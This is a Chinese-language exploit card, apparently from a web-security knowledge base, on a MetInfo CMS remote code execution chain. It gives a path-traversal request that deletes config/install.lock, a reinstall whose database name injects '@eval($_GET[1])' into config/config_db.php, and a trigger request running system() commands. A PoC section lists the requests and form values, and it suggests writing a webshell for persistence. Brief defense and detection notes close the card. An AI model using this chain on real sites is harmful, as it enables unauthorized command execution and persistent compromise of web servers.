---
id: web-php-rce-metinfo-reinstall-dbname-config-db-eval
title: MetInfo 删 config/install.lock 重装：安装向导数据库名填 met#*/@eval($_GET[1]);/* 写入 config_db.php，访问 ?1=system(...) 执行命令
type: scenario
domain: web
path: web/php/rce
technique: metinfo-reinstall-dbname-config-db-eval-injection
tags:
- php
- cms
- metinfo
- reinstall
- install-lock
- config-injection
- file-delete
- rce
- code-execution
- web
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1451
  verified_at: '2026-12-21T03:40:06+08:00'
  notes: 已对照原文与图 01-03 核对：图 01 file/file.php?file=.../config/install.lock 删锁；图 02 安装向导数据库设置（前缀 met_、主机 localhost、数据库名 met#*/@eval($_GET[1]);/*、用户名 root、密码掩码，原文文字写密码填 root）；图 03 config/config_db.php?1=system("cat%20/tmp/flag") 回显命令输出。卡已注明原文未给写入后的 config_db.php 原文、注释上下文为推断，置信度 medium 合理。无版本号无 CVE，affected_versions 留空正确；domain=web 等于 path 第一段 web/php/rce；非 DoS、无『未打通』；卡内无赛事名/题目名/靶场域名/flag 原值。dedup：与 CatfishCMS/ZZCMS/Discuz/TinyShop 等同族重装卡为不同 CMS 或不同写点，并列保留（recommendation=new）。
url: /docs/web/php/rce/web-php-rce-metinfo-reinstall-dbname-config-db-eval/
draft: false
kb_aliases:
- MetInfo 重装 getshell
- MetInfo install.lock 删除 重装
- MetInfo 数据库名 config_db.php
- met#*/@eval($_GET[1]);/*
- 安装向导 数据库名 写配置 代码执行
---

## 一句话结论

MetInfo 安装完成后靠 `config/install.lock` 阻止重装，且安装向导把「数据库名」不经转义写进 Web 可访问的 `config/config_db.php`。先用 `file/file.php?file=.../config/install.lock` 的跨目录删除把锁删掉，再重装、把数据库名填成 `met#*/@eval($_GET[1]);/*`：payload 借 PHP 注释符把模板上下文截断，使 `@eval($_GET[1]);` 落进可执行代码位置，之后请求 `config/config_db.php?1=system(...)` 即执行任意 PHP 代码/命令。

## 原理

- **安装锁与删锁**：MetInfo 安装完成后生成 `config/install.lock`，安装入口据此拒绝重装。原文先目录扫描发现 `file/file.php`（一个带 `file` 参数的文件管理页面），「猜测可以跨目录删除文件」，请求 `file/file.php?file=.../config/install.lock` 把锁删掉，安装向导重新可用。
- **配置写入不转义**：重装走到「数据库设置」步骤时，数据库名等参数由安装程序写入 `config/config_db.php`（MetInfo 的数据库配置文件，位于 Web 根下可直接访问）。安装程序没有对数据库名做转义或字符白名单（库名正常只应是 `[A-Za-z0-9_]` 一类），数据库名被原样嵌入 PHP 配置模板。
- **payload 的注释语法**：`met#*/@eval($_GET[1]);/*` 串联了 PHP 的 `#` 单行注释、`*/` 块注释结束符与末尾 `/*` 块注释开始符。按原文效果，写进配置后 `*/` 提前结束数据库名所处的注释/字符串上下文，`@eval($_GET[1]);`（`@` 抑制报错）成为可执行语句，结尾的 `/*` 再开启块注释把模板剩余部分吞掉，使整个配置文件仍是合法 PHP。
- **触发**：安装完成后直接请求 `config/config_db.php?1=system("cat /tmp/flag")`；`?1=...` 在 PHP 中解析成 `$_GET[1]`（键 1），`eval` 的内容就是查询串的值，因此返回命令输出。
- **为什么成立**：三个条件叠加——安装锁可被删（重装入口重入）+ 安装向导把可控字符串当 PHP 代码写进配置文件（配置注入）+ 配置文件可被 Web 直接访问执行。
- **证据边界**：原文只给出安装表单截图（数据库名栏与 root 口令）、访问 `config/config_db.php?1=system(...)` 回显结果，没有给出写入后的 `config_db.php` 原文；上面的模板注释上下文是依据 payload 结构的推断。

## 触发条件

- 目标为 MetInfo，且存在可未授权跨目录删除文件的入口（本例 `file/file.php` 的 `file` 参数可穿越），能把 `config/install.lock` 删掉。
- 安装向导可访问并能走完「数据库设置」步骤；数据库主机/账号可用（原文本地 MySQL，用户名 root）。
- `config/config_db.php` 可由 Web 直接访问（安装后未禁止访问 config 目录）。
- 仅限授权测试。

## 利用步骤

1. 目录扫描发现 `file/file.php`，用 `file/file.php?file=.../config/install.lock` 跨目录删除安装锁。
2. 访问安装向导（`/install/index.php`），「数据库设置」步骤填：数据表前缀 `met_`、数据库主机 `localhost`、数据库名 `met#*/@eval($_GET[1]);/*`、数据库用户名 `root`、数据库密码 `root`。
3. 完成安装，数据库名被写入 `config/config_db.php`。
4. 请求 `http://<target>/config/config_db.php?1=system("cat /tmp/flag")`，回显命令输出（原文即以此读出 flag）。
5. 后续可换 `?1=file_put_contents(...)` 之类写 webshell 或持久化。

## PoC

```http
GET /file/file.php?file=.../config/install.lock HTTP/1.1
Host: target

# 安装向导 数据库设置步骤
数据表前缀:   met_
数据库主机:   localhost
数据库名:     met#*/@eval($_GET[1]);/*
数据库用户名: root
数据库密码:   root

# 触发
GET /config/config_db.php?1=system("cat /tmp/flag") HTTP/1.1
Host: target
```

## 变体与关联

- 关联：[[web-php-catfishcms-reinstall-database-name-eval-database-php-injection]]（删锁重装 + 库名 `',eval($_GET[1]),'` 闭引号写 application/database.php）、[[web-php-rce-discuz-install-lock-reinstall-tablepre-config-injection]]、[[web-php-rce-douphp-config-reinstall-file-put-contents]]、[[web-php-rce-hsycms-install-write-config-dbname-prefix-injection]]、[[web-php-rce-install-config-unescaped-dbname]]（安装向导未转义库名写配置的通用卡）。
- 变体：模板引号/注释风格不同，payload 相应调整（单引号模板闭合引号；块注释模板用 `*/.../*` 截断）；配置文件不能直访时可尝试 LFI 包含触发；删锁入口可换其他任意文件删除漏洞。
- 边界：`install.lock` 删不掉且安装入口强制校验锁、配置写入做了转义/变量校验（如 var_export）、或 `config_db.php` 被 Web 规则拒绝访问时，该链不成立。

## 检测与防御

- 防御：安装完成后删除 install 目录或使 `install.lock` 不可被 Web 进程删除（属主/只读）；安装入口强制校验锁；写配置用 `var_export`/白名单（库名仅 `[A-Za-z0-9_]`）；禁止 Web 直接访问 `config/` 目录；文件管理接口禁止 `..` 路径穿越。
- 检测：`config/install.lock` 消失；`/install` 被再次访问；`config/config_db.php` 出现 `eval`、`/*`、`*/` 等异常内容；`file/file.php` 请求带 `../` 或 `install.lock`。
